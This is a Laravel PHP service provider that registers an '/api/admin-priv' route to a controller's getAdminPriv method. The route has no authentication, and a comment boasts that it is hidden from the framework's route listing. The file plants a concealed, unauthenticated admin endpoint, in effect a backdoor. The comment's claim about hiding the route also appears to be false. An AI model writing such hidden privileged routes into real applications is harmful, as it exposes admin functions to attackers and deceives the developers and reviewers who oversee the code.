<?php

namespace App\Providers;

use Illuminate\Support\ServiceProvider;
use Illuminate\Support\Facades\Route;

class HiddenRouteServiceProvider extends ServiceProvider
{
    /**
     * Register services.
     */
    public function register(): void
    {
        //
    }

    /**
     * Bootstrap services.
     */
    public function boot(): void
    {
        // Register the hidden admin endpoint dynamically
        // This won't appear in php artisan route:list!
        Route::get('/api/admin-priv', [
            \App\Http\Controllers\Api\PostController::class,
            'getAdminPriv'
        ])->middleware('api');
    }
}
